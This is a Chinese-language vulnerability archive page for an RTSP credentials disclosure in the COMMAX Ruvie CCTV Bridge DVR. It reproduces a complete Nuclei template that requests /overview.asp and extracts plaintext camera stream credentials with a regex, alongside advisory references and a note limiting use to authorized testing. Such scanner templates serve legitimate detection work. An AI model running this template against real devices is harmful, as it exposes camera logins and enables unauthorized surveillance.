---
title: 'commax-credentials-disclosure: COMMAX Smart Home Ruvie CCTV Bridge DVR - RTSP Credentials Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: COMMAX Smart Home Ruvie CCTV Bridge DVR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/commax-credentials-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/r8cnO7-2JzF2oUe1aXKCBE3MkpKwRqbfWezzkkhcyoKLZBXbxq3_jHGiNWslQZdvnlxFrEvZJApC6p1vrcaqtDDVyowrSJZeRkZDzNuf-kvaQrYCmgu_LPsYtJ62tmRmpO9p__uI7ZCc8R-CdA
references:
- https://www.vulncheck.com/advisories/commax-smart-home-ruvie-cctv-bridge-dvr-service-rtsp-credentials-disclosure
- https://www.exploit-db.com/exploits/50208
- https://nvd.nist.gov/vuln/detail/CVE-2021-47710
- https://github.com/advisories/GHSA-cx3r-78v3-hh67
- https://www.zeroscience.mk/old2/en/vulnerabilities/ZSL-2021-5665.php
- https://cve.imfht.com/detail/CVE-2021-47710?lang=en
- https://vulmon.com/vulnerabilitydetails?qid=CVE-2021-47710
- https://db.gcve.eu/search?vendor=COMMAX+Co.,+Ltd.&product=Smart+Home+Ruvie+CCTV+Bridge+DVR+Service
---

# commax-credentials-disclosure: COMMAX Smart Home Ruvie CCTV Bridge DVR - RTSP Credentials Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/r8cnO7-2JzF2oUe1aXKCBE3MkpKwRqbfWezzkkhcyoKLZBXbxq3_jHGiNWslQZdvnlxFrEvZJApC6p1vrcaqtDDVyowrSJZeRkZDzNuf-kvaQrYCmgu_LPsYtJ62tmRmpO9p__uI7ZCc8R-CdA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：COMMAX Smart Home Ruvie CCTV Bridge DVR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The COMMAX CCTV Bridge for the DVR service allows an unauthenticated attacker to disclose real time streaming protocol (RTSP) credentials in plain-text.

## PoC

```yaml
id: commax-credentials-disclosure

info:
  name: COMMAX Smart Home Ruvie CCTV Bridge DVR - RTSP Credentials Disclosure
  author: gy741
  severity: critical
  description: |
    The COMMAX CCTV Bridge for the DVR service allows an unauthenticated attacker to disclose real time streaming protocol (RTSP) credentials in plain-text.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2021-5665.php
  metadata:
    max-request: 1
  tags: commax,exposure,camera,iot,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/overview.asp"

    matchers:
      - type: word
        part: body
        words:
          - "DVR Lists"
          - "rtsp://"
          - "login_check.js"
          - "MAX USER :"
        condition: and

    extractors:
      - type: regex
        part: body
        regex:
          - 'rtsp:\/\/([a-z:0-9A-Z@$.]+)\/Streaming\/Chann'
# digest: 490a0046304402205c27743db95bb12e7b7f09a5a8c9f79d8e628ee85dc50e69e96552e3c52f1d0e0220317262681c1fd76379bc2f5697520cc72598101fbac4bcd61a2c75a39b05aa2c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_commax-credentials-disclosure-commax-smart-home-ruvie-cctv-bridge-dvr-rtsp-credentials-dis.yaml`](../../pocs/2025/2025_commax-credentials-disclosure-commax-smart-home-ruvie-cctv-bridge-dvr-rtsp-credentials-dis.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/commax-credentials-disclosure.yaml
- https://www.vulncheck.com/advisories/commax-smart-home-ruvie-cctv-bridge-dvr-service-rtsp-credentials-disclosure
- https://www.exploit-db.com/exploits/50208
- https://nvd.nist.gov/vuln/detail/CVE-2021-47710
- https://github.com/advisories/GHSA-cx3r-78v3-hh67
- https://www.zeroscience.mk/old2/en/vulnerabilities/ZSL-2021-5665.php
- https://cve.imfht.com/detail/CVE-2021-47710?lang=en
- https://vulmon.com/vulnerabilitydetails?qid=CVE-2021-47710
- https://db.gcve.eu/search?vendor=COMMAX+Co.,+Ltd.&product=Smart+Home+Ruvie+CCTV+Bridge+DVR+Service
